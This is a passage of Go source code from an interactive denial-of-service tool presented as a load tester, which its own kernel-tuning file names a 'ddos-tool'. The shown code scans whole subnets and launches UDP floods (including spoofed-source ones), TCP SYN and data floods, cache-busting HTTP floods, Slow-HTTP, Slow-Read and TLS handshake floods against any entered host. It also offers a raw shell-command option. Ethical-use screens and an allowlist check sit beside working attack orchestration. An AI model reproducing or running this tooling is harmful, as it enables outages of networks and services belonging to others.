			nextIP[j] = byte(sum % 256)
			carry = sum / 256
		}

		ips = append(ips, nextIP.String())
	}

	return ips, nil
}

// CheckActiveHosts - Check which hosts are active in the subnet
func CheckActiveHosts(ips []string, port int, timeout int) []string {
	var activeHosts []string
	var mutex sync.Mutex
	var wg sync.WaitGroup

	info(fmt.Sprintf("🔍 Scanning %d hosts on port %d...", len(ips), port))
	addResult(fmt.Sprintf("Scanning %d hosts on port %d", len(ips), port))

	semaphore := make(chan struct{}, 50) // Max 50 concurrent scans
	var activeCount int32 = 0

	for _, ip := range ips {
		wg.Add(1)
		go func(ip string) {
			defer wg.Done()
			semaphore <- struct{}{}
			defer func() { <-semaphore }()

			conn, err := net.DialTimeout("tcp", net.JoinHostPort(ip, strconv.Itoa(port)),
				time.Duration(timeout)*time.Millisecond)
			if err == nil {
				conn.Close()
				mutex.Lock()
				activeHosts = append(activeHosts, ip)
				mutex.Unlock()
				atomic.AddInt32(&activeCount, 1)
				info(fmt.Sprintf("✅ Active host found: %s:%d", ip, port))
			}
		}(ip)
	}

	wg.Wait()
	success(fmt.Sprintf("✅ Found %d active hosts out of %d",
		atomic.LoadInt32(&activeCount), len(ips)))
	addResult(fmt.Sprintf("Found %d active hosts", atomic.LoadInt32(&activeCount)))
	return activeHosts
}

// SubnetAttack - Attack all hosts in a subnet
func SubnetAttack(cidr string, port int, duration int, packetSize int,
	method string, maxThreads int) {
	if ok, reason := isTargetAllowed(cidr); !ok {
		errorMsg(fmt.Sprintf("Scope Guard blocked subnet %s: %s", cidr, reason))
		return
	}

	info(fmt.Sprintf("🌐 Starting subnet attack on %s", cidr))
	addResult(fmt.Sprintf("Subnet attack started: %s", cidr))

	// Parse subnet
	ips, err := ParseCIDR(cidr)
	if err != nil {
		errorMsg(fmt.Sprintf("❌ Invalid CIDR: %v", err))
		return
	}

	info(fmt.Sprintf("📊 CIDR %s contains %d IPs", cidr, len(ips)))

	// Check active hosts
	activeHosts := CheckActiveHosts(ips, port, config.ScanTimeout)

	if len(activeHosts) == 0 {
		warning("⚠️ No active hosts found in the subnet")
		addResult("No active hosts found in subnet")
		return
	}

	info(fmt.Sprintf("🎯 Starting attack on %d active hosts", len(activeHosts)))
	addResult(fmt.Sprintf("Attacking %d active hosts in %s", len(activeHosts), cidr))

	// Start attack with thread control
	if maxThreads <= 0 {
		maxThreads = 1
	}
	var wg sync.WaitGroup
	semaphore := make(chan struct{}, maxThreads)
	var attackCount int64 = 0

	for _, targetIP := range activeHosts {
		wg.Add(1)
		go func(ip string) {
			defer wg.Done()
			semaphore <- struct{}{}
			defer func() { <-semaphore }()

			info(fmt.Sprintf("⚔️ Attacking %s:%d", ip, port))

			// Select attack method
			switch method {
			case "udp":
				udpPlainFlood(ip, port, duration, packetSize)
			case "udp-random":
				udpRandomFlood(ip, port, duration, packetSize)
			case "udp-spoof":
				udpSpoofFlood(ip, port, duration, packetSize)
			case "tcp-syn":
				tcpSynFloodSingle(ip, port, duration)
			case "tcp-data":
				tcpDataFloodSingle(ip, port, duration, packetSize)
			default:
				udpPlainFlood(ip, port, duration, packetSize)
			}

			atomic.AddInt64(&attackCount, 1)
			info(fmt.Sprintf("✅ Completed attack on %s (%d/%d)",
				ip, atomic.LoadInt64(&attackCount), len(activeHosts)))
		}(targetIP)
	}

	wg.Wait()
	success(fmt.Sprintf("🎉 Subnet attack completed! Attacked %d hosts",
		atomic.LoadInt64(&attackCount)))
	addResult(fmt.Sprintf("Subnet attack completed: %d hosts",
		atomic.LoadInt64(&attackCount)))
}

// SubnetAttackMenu - Subnet attack configuration menu
func SubnetAttackMenu() {
	printColor(colorPurple, "\n🌐 SUBNET ATTACK CONFIGURATION\n")
	printColor(colorYellow, "================================\n")

	printColor(colorCyan, "Enter CIDR (e.g., 192.168.1.0/24): ")
	cidr := readLine("")

	// Validate CIDR
	_, _, err := net.ParseCIDR(cidr)
	if err != nil {
		errorMsg(fmt.Sprintf("❌ Invalid CIDR format: %v", err))
		return
	}

	info(fmt.Sprintf("✅ Valid CIDR: %s", cidr))

	port := validateInt("📌 Port to scan/attack (1-65535): ", 1, 65535)
	duration := int(validateFloat("⏱️ Attack duration per host (seconds): ", 1))
	packetSize := validateInt("📦 Packet size (bytes, 1-65500): ", 1, 65500)
	maxThreads := validateInt("🧵 Max concurrent attacks (1-50): ", 1, 50)

	printColor(colorYellow, "\n⚔️ Attack Method:\n")
	printColor(colorYellow, "1. UDP Plain\n")
	printColor(colorYellow, "2. UDP Random\n")
	printColor(colorYellow, "3. UDP Spoof\n")
	printColor(colorYellow, "4. TCP SYN\n")
	printColor(colorYellow, "5. TCP Data\n")

	methodChoice := validateInt("Select method (1-5): ", 1, 5)

	methodMap := map[int]string{
		1: "udp",
		2: "udp-random",
		3: "udp-spoof",
		4: "tcp-syn",
		5: "tcp-data",
	}

	method := methodMap[methodChoice]

	// Confirmation
	printColor(colorRed, "\n⚠️  WARNING: You are about to attack a whole subnet!\n")
	printColor(colorYellow, "This will attack ALL active hosts in the subnet.\n")
	printColor(colorRed, "Only continue if you have proper authorization.\n\n")
	printColor(colorYellow, "Do you want to continue? (yes/no): ")
	confirm := readLine("")

	if strings.ToLower(confirm) != "yes" && strings.ToLower(confirm) != "y" {
		info("❌ Subnet attack cancelled.")
		addResult("Subnet attack cancelled by user")
		return
	}

	info("🚀 Starting subnet attack...")
	SubnetAttack(cidr, port, duration, packetSize, method, maxThreads)
}

// ============ ETHICAL GUIDELINES ============

func showEthicalGuidelines() {
	printColor(colorCyan, "\n====================================\n")
	printColor(colorCyan, "   ETHICAL TESTING GUIDELINES\n")
	printColor(colorCyan, "====================================\n\n")

	printColor(colorYellow, "🔒 LEGAL REQUIREMENTS:\n")
	printColor(colorWhite, "1. You must have WRITTEN permission from the system owner\n")
	printColor(colorWhite, "2. Only test systems you own or have explicit authorization for\n")
	printColor(colorWhite, "3. Follow all applicable local, state, and federal laws\n")
	printColor(colorWhite, "4. Respect privacy and data protection regulations\n\n")

	printColor(colorYellow, "✅ ACCEPTABLE USE CASES:\n")
	printColor(colorWhite, "✓ Internal network security assessments\n")
	printColor(colorWhite, "✓ Authorized penetration testing engagements\n")
	printColor(colorWhite, "✓ Educational demonstrations in controlled environments\n")
	printColor(colorWhite, "✓ Performance testing on YOUR OWN infrastructure\n")
	printColor(colorWhite, "✓ Bug bounty programs with explicit scope\n\n")

	printColor(colorRed, "❌ PROHIBITED USES:\n")
	printColor(colorWhite, "✗ Any unauthorized testing or attacks\n")
	printColor(colorWhite, "✗ Denial of Service against production systems\n")
	printColor(colorWhite, "✗ Testing systems without explicit permission\n")
	printColor(colorWhite, "✗ Using this tool for malicious purposes\n")
	printColor(colorWhite, "✗ Any use that violates laws or regulations\n\n")

	printColor(colorYellow, "📝 RESPONSIBLE DISCLOSURE:\n")
	printColor(colorWhite, "If you discover vulnerabilities during authorized testing:\n")
	printColor(colorWhite, "1. Document findings thoroughly\n")
	printColor(colorWhite, "2. Report responsibly to the system owner\n")
	printColor(colorWhite, "3. Allow reasonable time for remediation\n")
	printColor(colorWhite, "4. Do NOT share findings publicly without permission\n\n")

	printColor(colorGreen, "====================================\n")
	printColor(colorGreen, "   Remember: With great power\n")
	printColor(colorGreen, "   comes great responsibility.\n")
	printColor(colorGreen, "====================================\n\n")

	fmt.Print(colorYellow + "Press Enter to continue...")
	readLine("")
}

// ============ ADVANCED FEATURES ============

// Network diagnostics
func networkDiagnostics(target string) {
	host := extractHost(target)
	if host == "" {
		errorMsg("Invalid target for network diagnostics")
		return
	}
	info("Running network diagnostics...")
	addResult(fmt.Sprintf("Network diagnostics started for: %s", host))

	if pingPath, err := exec.LookPath("ping"); err == nil {
		args := []string{"-c", "4", host}
		if runtime.GOOS == "windows" {
			args = []string{"-n", "4", host}
		}
		cmd := exec.Command(pingPath, args...)
		out, err := cmd.CombinedOutput()
		if err != nil {
			warning(fmt.Sprintf("Ping result: %v\n%s", err, strings.TrimSpace(string(out))))
		} else {
			success("Ping completed:")
			fmt.Println(string(out))
			addResult(fmt.Sprintf("Ping completed for: %s", host))
		}
	} else {
		warning("ping command not found")
	}

	traceBin := "traceroute"
	if runtime.GOOS == "windows" {
		traceBin = "tracert"
	}
	if tracePath, err := exec.LookPath(traceBin); err == nil {
		info("Running " + traceBin + "...")
		cmd := exec.Command(tracePath, host)
		cmd.Stdout = os.Stdout
		cmd.Stderr = os.Stderr
		if err := cmd.Run(); err != nil {
			errorMsg(fmt.Sprintf("Traceroute error: %v", err))
		}
	} else {
		warning(traceBin + " command not found")
	}
}

// System information
func systemInfo() {
	info("Collecting system information...")
	addResult("System information collected")

	commands := []string{
		"uname -a",
		"whoami",
		"pwd",
		"date",
		"uptime",
	}

	if runtime.GOOS == "windows" {
		commands = []string{
			"systeminfo | findstr /B /C:\"OS Name\"",
			"whoami",
			"echo %cd%",
			"date /t",
			"time /t",
		}
	}

	results, err := ShelloutMultiple(commands)
	if err != nil {
		errorMsg(fmt.Sprintf("System info error: %v", err))
	} else {
		success("System information:")
		for i, result := range results {
			if result != "" {
				fmt.Printf("Command %d:\n%s\n", i+1, result)
			}
		}
	}
}

// ============ INPUT VALIDATION ============

var (
	stdinLineCh = make(chan string)
	ctrlCCh     = make(chan struct{}, 1)
	stdinOnce   sync.Once
)

func initInteractiveInput() {
	stdinOnce.Do(func() {
		go func() {
			reader := bufio.NewReader(os.Stdin)
			for {
				line, err := reader.ReadString('\n')
				if err != nil && line == "" {
					close(stdinLineCh)
					return
				}
				stdinLineCh <- line
			}
		}()

		sigCh := make(chan os.Signal, 1)
		signal.Notify(sigCh, os.Interrupt)
		go func() {
			for range sigCh {
				if isTestActive() {
					continue
				}
				select {
				case ctrlCCh <- struct{}{}:
				default:
				}
			}
		}()
	})
}

func confirmCtrlCExit() bool {
	for {
		select {
		case <-ctrlCCh:
		default:
		}
		fmt.Print(colorYellow + "\n[!] Ctrl+C detected! Are you sure you want to terminate the program? (y/yes to exit, n/no to continue): " + colorReset)
		select {
		case line, ok := <-stdinLineCh:
			if !ok {
				return true
			}
			ans := strings.ToLower(strings.TrimSpace(line))
			switch ans {
			case "y", "yes":
				printColor(colorRed, "\nExiting...\n")
				return true
			case "n", "no", "":
				printColor(colorGreen, "Continuing...\n")
				return false
			default:
				warning("Please type 'yes'/'y' to exit or 'no'/'n' to continue.")
			}
		case <-ctrlCCh:
			continue
		}
	}
}

// readLine reads a full trimmed line from stdin (supporting spaces, empty input, and Ctrl+C confirmation).
func readLine(prompt string) string {
	initInteractiveInput()
	if prompt != "" {
		fmt.Print(colorBlue + prompt + colorReset)
	}
	for {
		select {
		case line, ok := <-stdinLineCh:
			if !ok {
				return ""
			}
			return strings.TrimSpace(line)
		case <-ctrlCCh:
			if confirmCtrlCExit() {
				os.Exit(0)
			}
			if prompt != "" {
				fmt.Print(colorBlue + prompt + colorReset)
			}
		}
	}
}

func validateInt(prompt string, minVal, maxVal int) int {
	for {
		input := readLine(prompt)

		value, err := strconv.Atoi(input)
		if err != nil {
			errorMsg("Invalid input! Please enter a number.")
			continue
		}

		if value >= minVal && value <= maxVal {
			return value
		}
		errorMsg(fmt.Sprintf("Value must be between %d and %d.", minVal, maxVal))
	}
}

func validateFloat(prompt string, minVal float64) float64 {
	for {
		input := readLine(prompt)

		value, err := strconv.ParseFloat(input, 64)
		if err != nil {
			errorMsg("Invalid input! Please enter a number.")
			continue
		}

		if value >= minVal {
			return value
		}
		errorMsg(fmt.Sprintf("Value must be at least %.0f.", minVal))
	}
}

// ============ MENU FUNCTIONS ============

func startAttack() {
	for {
		printColor(colorBlue, "\n=== Attack / Load Test Configuration ===\n")
		printColor(colorBlue, "1. UDP Flood\n")
		printColor(colorBlue, "2. TCP SYN Flood\n")
		printColor(colorBlue, "3. TCP Data Flood\n")
		printColor(colorBlue, "4. HTTP Flood (Domain/URL, Profiles, Weighted Scenario)\n")
		printColor(colorBlue, "5. UDP Spoof Flood\n")
		printColor(colorBlue, "6. Multi-Target Attack\n")
		printColor(colorBlue, "7. DNS Query Load Test (ns1/ns2 / Local DNS)\n")
		printColor(colorBlue, "8. WebSocket Load Test (ws:// / wss://)\n")
		printColor(colorBlue, "9. HTTP/2 Multiplexed Stream Test\n")
		printColor(colorBlue, "10. More Protocols (HTTP/3, TLS, Slow-HTTP, gRPC, GraphQL, SSE, ICMP, Mixed...)\n")
		printColor(colorBlue, "11. Back to Main Menu\n")

		method := validateInt("Select method (1-11): ", 1, 11)
		if method == 11 {
			return
		}

		if method == 10 {
			moreProtocolsMenu()
			continue
		}

		if method == 7 {
			server := readLine("DNS Server IP or Domain (e.g. 127.0.0.1 or ns1.example.com): ")
			port := validateInt("DNS Port (usually 53): ", 1, 65535)
			qDomain := readLine("Domain to query (e.g. example.com): ")
			qType := readLine("Query Type (A, AAAA, MX, TXT, NS — default A): ")
			if qType == "" {
				qType = "A"
			}
			duration := int(validateFloat("Duration (seconds): ", 1))
			printPreFlightSummary()
			dnsQueryLoadTest(server, port, qDomain, qType, duration)
			continue
		}

		if method == 8 {
			wsURL := readLine("WebSocket URL (e.g. wss://example.com/ws or ws://localhost:8080/ws): ")
			if !strings.HasPrefix(wsURL, "ws://") && !strings.HasPrefix(wsURL, "wss://") {
				wsURL = "wss://" + wsURL
			}
			duration := int(validateFloat("Duration (seconds): ", 1))
			printPreFlightSummary()
			webSocketLoadTest(wsURL, duration)
			continue
		}

		if method == 9 {
			urlStr := readLine("HTTPS URL or Domain (e.g. https://example.com): ")
			if !strings.HasPrefix(urlStr, "http://") && !strings.HasPrefix(urlStr, "https://") {
				urlStr = "https://" + urlStr
			}
			duration := int(validateFloat("Duration (seconds): ", 1))
			selectHTTPProfileMenu()
			printPreFlightSummary()
			http2StreamLoadTest(urlStr, duration)
			continue
		}

		if method == 4 {
			urlStr := readLine("Target URL or Domain (no IP needed, e.g. https://example.com): ")
			if !strings.HasPrefix(urlStr, "http://") && !strings.HasPrefix(urlStr, "https://") {
				urlStr = "https://" + urlStr
			}
			duration := int(validateFloat("Duration (seconds): ", 1))

			mChoice := readLine("HTTP Method: 1. GET (default)  2. HEAD  3. POST: ")
			switch mChoice {
			case "2":
				config.HTTPMethod = http.MethodHead
			case "3":
				config.HTTPMethod = http.MethodPost
			default:
				config.HTTPMethod = http.MethodGet
			}

			cbChoice := readLine("Enable Cache-Busting query (?_cb=...) to bypass edge cache? (y/n): ")
			config.CacheBust = strings.ToLower(cbChoice) == "y" || strings.ToLower(cbChoice) == "yes"

			pathsInput := readLine("Optional Paths to rotate (comma-separated, e.g. /,/login,/api/health or Enter to skip): ")
			if parsedPaths, err := parsePathsSpec(pathsInput); err == nil && len(parsedPaths) > 0 {
				config.TargetPaths = parsedPaths
			} else {
				config.TargetPaths = nil
			}

			scenInput := readLine("Optional Weighted Scenario (e.g. 60:GET:/,30:GET:/api,10:POST:/login or Enter to skip): ")
			config.ScenarioSpec = strings.TrimSpace(scenInput)

			burstInput := readLine("Enable Burst/Spike mode? (y/n): ")
			config.BurstEnabled = strings.ToLower(burstInput) == "y" || strings.ToLower(burstInput) == "yes"

			selectHTTPProfileMenu()
			baseInput := strings.ToLower(strings.TrimSpace(readLine("Run pre-flight baseline latency probe? (y/n): ")))
			var idleP50, idleP95 float64
			if baseInput == "y" || baseInput == "yes" {
				idleP50, idleP95 = measureBaseline(urlStr)
			}
			printPreFlightSummary()
			httpFlood(urlStr, duration)
			if idleP95 > 0 {
				printBaselineDelta(idleP50, idleP95)
			}
			continue
		}

		if method == 6 {
			targetStr := readLine("Target IPs or Domains (comma separated): ")
			rawTargets := strings.Split(targetStr, ",")
			var targets []string
			for _, t := range rawTargets {
				resolved, err := resolveTargetToIP(t)
				if err != nil {
					errorMsg(err.Error())
					continue
				}
				targets = append(targets, resolved)
			}
			if len(targets) == 0 {
				errorMsg("No valid targets to test.")
				continue
			}
			port := validateInt("Port (1-65535): ", 1, 65535)
			duration := int(validateFloat("Duration (seconds): ", 1))
			packetSize := validateInt("Packet size (bytes): ", 1, 65500)
			printPreFlightSummary()
			multiTargetAttack(targets, port, duration, packetSize)
			continue
		}

		targetInput := readLine("Target IP or Domain: ")
		ip, err := resolveTargetToIP(targetInput)
		if err != nil {
			errorMsg(err.Error())
			continue
		}

		port := validateInt("Port (1-65535): ", 1, 65535)
		duration := int(validateFloat("Duration (seconds): ", 1))

		if method == 1 || method == 5 {
			packetSize := validateInt("Packet size (bytes, 1-65500): ", 1, 65500)
			printPreFlightSummary()
			if method == 1 {
				udpPlainFlood(ip, port, duration, packetSize)
			} else {
				udpSpoofFlood(ip, port, duration, packetSize)
			}
		} else if method == 2 {
			printPreFlightSummary()
			tcpSynFloodMulti(ip, port, duration)
		} else if method == 3 {
			packetSize := validateInt("Packet size (bytes): ", 1, 65500)
			printPreFlightSummary()
			tcpDataFloodMulti(ip, port, duration, packetSize)
		}
	}
}

func moreProtocolsMenu() {
	for {
		printColor(colorBlue, "\n=== Extended L4/L7 Protocol Load Tests ===\n")
		printColor(colorBlue, "1. HTTP/3 QUIC Initial Probes\n")
		printColor(colorBlue, "2. TLS Handshake Flood\n")
		printColor(colorBlue, "3. Slow-HTTP (Connection Hold)\n")
		printColor(colorBlue, "4. Slow-Read (Small-Window Read)\n")
		printColor(colorBlue, "5. HTTP Byte-Range Flood\n")
		printColor(colorBlue, "6. SSE (Server-Sent Events) Load Test\n")
		printColor(colorBlue, "7. gRPC (HTTP/2) Load Test\n")
		printColor(colorBlue, "8. GraphQL Load Test\n")
		printColor(colorBlue, "9. SMTP Load Test\n")
		printColor(colorBlue, "10. SSH Banner/KEX Load Test\n")
		printColor(colorBlue, "11. ICMP Echo Load Test\n")
		printColor(colorBlue, "12. Mixed L4+L7 Combined Load Test\n")
		printColor(colorBlue, "13. Back to Attack Menu\n")

		choice := validateInt("Select protocol (1-13): ", 1, 13)
		if choice == 13 {
			return
		}

		ensureHTTP := func(raw string) string {
			if !strings.HasPrefix(raw, "http://") && !strings.HasPrefix(raw, "https://") {
				return "https://" + raw
			}
			return raw
		}

		switch choice {
		case 1:
			target := readLine("Target Host or Domain: ")
			port := validateInt("QUIC Port (usually 443): ", 1, 65535)
			duration := int(validateFloat("Duration (seconds): ", 1))
			printPreFlightSummary()
			quicInitialLoadTest(target, port, duration)
		case 2:
			target := readLine("Target Host or Domain: ")
			port := validateInt("TLS Port (usually 443): ", 1, 65535)
			duration := int(validateFloat("Duration (seconds): ", 1))
			printPreFlightSummary()
			tlsHandshakeLoadTest(target, port, duration)
		case 3:
			u := ensureHTTP(readLine("Target URL or Domain: "))
			duration := int(validateFloat("Duration (seconds): ", 1))
			printPreFlightSummary()
			slowHTTPLoadTest(u, duration)
		case 4:
			u := ensureHTTP(readLine("Target URL or Domain: "))
			duration := int(validateFloat("Duration (seconds): ", 1))
			printPreFlightSummary()
			slowReadLoadTest(u, duration)
		case 5:
			u := ensureHTTP(readLine("Target URL or Domain: "))
			duration := int(validateFloat("Duration (seconds): ", 1))
			printPreFlightSummary()
			httpRangeLoadTest(u, duration)
		case 6:
			u := ensureHTTP(readLine("Target URL or Domain: "))
			duration := int(validateFloat("Duration (seconds): ", 1))
			printPreFlightSummary()
			sseLoadTest(u, duration)
		case 7:
			u := ensureHTTP(readLine("Target URL or Domain: "))
			duration := int(validateFloat("Duration (seconds): ", 1))
			printPreFlightSummary()
			grpcLoadTest(u, duration)
		case 8:
			u := ensureHTTP(readLine("Target URL or Domain: "))
			duration := int(validateFloat("Duration (seconds): ", 1))
			printPreFlightSummary()
			graphqlLoadTest(u, duration)
		case 9:
			target := readLine("Target Host or IP: ")
			port := validateInt("SMTP Port (25/587/465): ", 1, 65535)
			duration := int(validateFloat("Duration (seconds): ", 1))
			printPreFlightSummary()
			smtpLoadTest(target, port, duration)
		case 10:
			target := readLine("Target Host or IP: ")
			port := validateInt("SSH Port (usually 22): ", 1, 65535)
			duration := int(validateFloat("Duration (seconds): ", 1))
			printPreFlightSummary()
			sshKexLoadTest(target, port, duration)
		case 11:
			target := readLine("Target Host or IP: ")
			duration := int(validateFloat("Duration (seconds): ", 1))
			packetSize := validateInt("Payload size (bytes, 1-1400): ", 1, 1400)
			printPreFlightSummary()
			icmpLoadTest(target, duration, packetSize)
		case 12:
			target := readLine("Target Host or Domain: ")
			port := validateInt("Port (usually 443 or 80): ", 1, 65535)
			duration := int(validateFloat("Duration (seconds): ", 1))
			packetSize := validateInt("L4 packet size (bytes, 1-65500): ", 1, 65500)
			printPreFlightSummary()
			mixedLoadTest(target, port, duration, packetSize)
		}
	}
}

func printPreFlightSummary() {
	threadStatus := "Single-Thread (1)"
	if config.MultiThreadEnabled {
		threadStatus = fmt.Sprintf("Multi-Thread (%d)", getWorkerCount())
	}
	proxyStatus := "Disabled (Direct IP)"
	if isProxyEnabled() {
		proxyMutex.Lock()
		n := len(proxyList)
		proxyMutex.Unlock()
		proxyStatus = fmt.Sprintf("Enabled (%d loaded)", n)
	}
	info(fmt.Sprintf("Pre-Flight: Threads=%s | Proxy=%s | ScopeGuard=%t",
		threadStatus, proxyStatus, config.ScopeGuardEnabled))
}


func advancedFeatures() {
	for {
		printColor(colorPurple, "\n🛠️ Advanced Features:\n")
		printColor(colorPurple, "1. IP Spoofing Flood\n")
		printColor(colorPurple, "2. Multi-Target Attack\n")
		printColor(colorPurple, "3. Pause/Resume Attack\n")
		printColor(colorPurple, "4. Network Diagnostics\n")
		printColor(colorPurple, "5. System Info\n")
		printColor(colorPurple, "6. Run Shell Command\n")
		printColor(colorPurple, "7. Back to Main Menu\n")

		choice := validateInt("Choice (1-7): ", 1, 7)

		switch choice {
		case 1:
			targetInput := readLine("Target IP or Domain: ")
			ip, err := resolveTargetToIP(targetInput)
			if err != nil {
				errorMsg(err.Error())
				continue
			}
			port := validateInt("Port: ", 1, 65535)
			duration := int(validateFloat("Duration (seconds): ", 1))
			packetSize := validateInt("Packet size: ", 1, 65500)
			printPreFlightSummary()
			udpSpoofFlood(ip, port, duration, packetSize)

		case 2:
			targetStr := readLine("Target IPs (comma separated): ")
			targets := strings.Split(targetStr, ",")
			for i := range targets {
				targets[i] = strings.TrimSpace(targets[i])
			}
			port := validateInt("Port: ", 1, 65535)
			duration := int(validateFloat("Duration (seconds): ", 1))
			packetSize := validateInt("Packet size: ", 1, 65500)
			printPreFlightSummary()
			multiTargetAttack(targets, port, duration, packetSize)

		case 3:
			printColor(colorYellow, "1. Pause\n")
			printColor(colorYellow, "2. Resume\n")
			pauseChoice := validateInt("Choice (1-2): ", 1, 2)
			if pauseChoice == 1 {
				pauseAttackFunc()
			} else {
				resumeAttackFunc()
			}

		case 4:
			extendedDiagnosticsMenu()

		case 5:
			systemInfo()

		case 6:
			cmd := readLine("Shell command: ")
			output, err := Shellout(cmd)
			if err != nil {
				errorMsg(fmt.Sprintf("Command execution failed: %v", err))
			} else {
				success("Command output:")
				fmt.Println(output)
			}

		case 7:
			return
		}
	}
}

func configureHeadersAndPathsMenu() {
	for {
		printColor(colorYellow, "\n🧾 Custom Headers & Target Paths:\n")
		fmt.Printf("  Current Headers: %v\n", config.CustomHeaders)
		fmt.Printf("  Current Paths:   %v\n", config.TargetPaths)
		fmt.Println("1. Add / Update Custom Header (e.g. Authorization: Bearer ...)")
		fmt.Println("2. Set Cookie Header")
		fmt.Println("3. Clear Custom Headers")
		fmt.Println("4. Set Target Paths (comma-separated or file path)")
		fmt.Println("5. Clear Target Paths")
		fmt.Println("6. Back")

		choice := validateInt("Choice (1-6): ", 1, 6)
		switch choice {
		case 1:
			line := readLine("Header (Key: Value): ")
			idx := strings.Index(line, ":")
			if idx <= 0 {
				errorMsg("Invalid header format. Use 'Key: Value'.")
				continue
			}
			if config.CustomHeaders == nil {
				config.CustomHeaders = make(map[string]string)
			}
			k := strings.TrimSpace(line[:idx])
			v := strings.TrimSpace(line[idx+1:])
			config.CustomHeaders[k] = v
			saveConfig(activeConfigPath)
			success(fmt.Sprintf("Set header %s", k))
		case 2:
			cookie := readLine("Cookie value (e.g. session=abc123): ")
			if cookie != "" {
				if config.CustomHeaders == nil {
					config.CustomHeaders = make(map[string]string)
				}
				config.CustomHeaders["Cookie"] = cookie
				saveConfig(activeConfigPath)
				success("Cookie header saved")
			}
		case 3:
			config.CustomHeaders = nil
			saveConfig(activeConfigPath)
			success("Cleared custom headers")
		case 4:
			spec := readLine("Paths (e.g. /,/login,/api/health or paths.txt): ")
			paths, err := parsePathsSpec(spec)
			if err != nil {
				errorMsg(err.Error())
				continue
			}
			config.TargetPaths = paths
			saveConfig(activeConfigPath)
			success(fmt.Sprintf("Saved %d target path(s)", len(paths)))
		case 5:
			config.TargetPaths = nil
			saveConfig(activeConfigPath)
			success("Cleared target paths")
		case 6:
			return
		}
	}
}

func configureSettings() {
	for {
		modeLabel := "Single-Thread (1)"
		if config.MultiThreadEnabled {
			modeLabel = fmt.Sprintf("Multi-Thread (%d threads)", getWorkerCount())
		}
		printColor(colorYellow, fmt.Sprintf("\n⚙️ Configuration Settings (Active: %s):\n", activeConfigPath))
		printColor(colorYellow, fmt.Sprintf("1. Thread Mode (current: %s)\n", modeLabel))
		printColor(colorYellow, fmt.Sprintf("2. Auto Refresh / Live Dashboard (current: %t)\n", config.AutoRefresh))
		printColor(colorYellow, fmt.Sprintf("3. Save Logs (current: %t)\n", config.SaveLogs))
		printColor(colorYellow, fmt.Sprintf("4. Max Subnet Threads (current: %d)\n", config.MaxSubnetThreads))
		printColor(colorYellow, fmt.Sprintf("5. Scan Timeout (current: %dms)\n", config.ScanTimeout))
		printColor(colorYellow, fmt.Sprintf("6. Rate Limit RPS/PPS (current: %d, 0=unlimited)\n", config.RateLimitRPS))
		printColor(colorYellow, fmt.Sprintf("7. Ramp-Up Duration (current: %ds)\n", config.RampUpSeconds))
		printColor(colorYellow, fmt.Sprintf("8. 🛡️ Scope Guard / Allowlist (current: %t)\n", config.ScopeGuardEnabled))
		printColor(colorYellow, "9. 📁 Switch / Load Client Config File\n")
		printColor(colorYellow, "10. 🧾 Custom Headers & Paths Settings\n")
		printColor(colorYellow, "11. 🖥️  Source Server Specs & Thread Capacity\n")
		printColor(colorYellow, "12. ⚡ Kernel, Swap & Server Optimization\n")
		printColor(colorYellow, "13. Reset to Default\n")
		printColor(colorYellow, "14. Back to Main Menu\n")

		choice := validateInt("Choice (1-14): ", 1, 14)

		switch choice {
		case 1:
			printColor(colorYellow, "1. Single Thread (default)\n2. Multi Thread (custom thread count)\n")
			tChoice := validateInt("Choice (1-2): ", 1, 2)
			if tChoice == 1 {
				config.MultiThreadEnabled = false
				saveConfig(activeConfigPath)
				success("Thread mode updated: Single-Thread (1 worker)")
			} else {
				specs := getServerSpecs()
				printServerSpecs(specs)
				newThreads := validateInt(fmt.Sprintf("New thread count (2-%d, recommended %d): ", specs.MaxSafeThreads, specs.RecommendedThreads), 2, specs.MaxSafeThreads)
				if newThreads > specs.RecommendedThreads {
					warning(fmt.Sprintf("%d threads exceeds recommended (%d) — bottleneck: %s", newThreads, specs.RecommendedThreads, specs.BottleneckReason))
				}
				config.MultiThreadEnabled = true
				config.ThreadCount = newThreads
				saveConfig(activeConfigPath)
				success(fmt.Sprintf("Multi-Thread enabled with %d threads", newThreads))
			}

		case 2:
			config.AutoRefresh = !config.AutoRefresh
			saveConfig(activeConfigPath)
			success(fmt.Sprintf("Auto Refresh: %t", config.AutoRefresh))

		case 3:
			config.SaveLogs = !config.SaveLogs
			saveConfig(activeConfigPath)
			success(fmt.Sprintf("Save Logs: %t", config.SaveLogs))

		case 4:
			newMaxThreads := validateInt("New max subnet threads (1-100): ", 1, 100)
			config.MaxSubnetThreads = newMaxThreads
			saveConfig(activeConfigPath)
			success(fmt.Sprintf("Max subnet threads updated: %d", newMaxThreads))

		case 5:
			newTimeout := validateInt("New scan timeout in ms (500-5000): ", 500, 5000)
			config.ScanTimeout = newTimeout
			saveConfig(activeConfigPath)
			success(fmt.Sprintf("Scan timeout updated: %dms", newTimeout))

		case 6:
			newRPS := validateInt("New rate limit RPS/PPS (0 = unlimited, max 100000): ", 0, 100000)
			config.RateLimitRPS = newRPS
			saveConfig(activeConfigPath)
			success(fmt.Sprintf("Rate limit updated: %d/s", newRPS))

		case 7:
			newRamp := validateInt("New ramp-up duration in seconds (0-300): ", 0, 300)
			config.RampUpSeconds = newRamp
			saveConfig(activeConfigPath)
			success(fmt.Sprintf("Ramp-up updated: %ds", newRamp))

		case 8:
			configureScopeGuardMenu()

		case 9:
			cfgFile := readLine("Config filename (e.g. client-a.json): ")
			if cfgFile != "" {
				activeConfigPath = cfgFile
				if err := loadConfig(activeConfigPath); err != nil {
					errorMsg(err.Error())
				}
			}

		case 10:
			configureHeadersAndPathsMenu()

		case 11:
			printServerSpecs(getServerSpecs())

		case 12:
			rep := buildOptimizationReport()
			printOptimizationReport(rep)
			if rep.PendingCount > 0 {
				ans := strings.ToLower(strings.TrimSpace(readLine("Apply available optimizations now? (y/n): ")))
				if ans == "y" || ans == "yes" {
					applied := applyServerOptimizations()
					printOptimizationReport(applied)
					if runtime.GOOS == "linux" && isRootUser() {
						pAns := strings.ToLower(strings.TrimSpace(readLine("Persist kernel tuning across reboots (/etc/sysctl.d/99-ddos-tool.conf)? (y/n): ")))
						if pAns == "y" || pAns == "yes" {
							if msg, err := persistLinuxOptimizations(); err != nil {
								errorMsg(err.Error())
							} else {
								success(msg)
							}
						}
					}
				}
			}
			if runtime.GOOS == "linux" && (Exists(linuxSysctlPersistPath) || Exists(linuxOptBackupPath)) {
				rAns := strings.ToLower(strings.TrimSpace(readLine("Rollback persisted kernel optimizations? (y/n): ")))
				if rAns == "y" || rAns == "yes" {
					if msg, err := rollbackServerOptimizations(); err != nil {
						errorMsg(err.Error())
					} else {
						success(msg)
					}
				}
			}

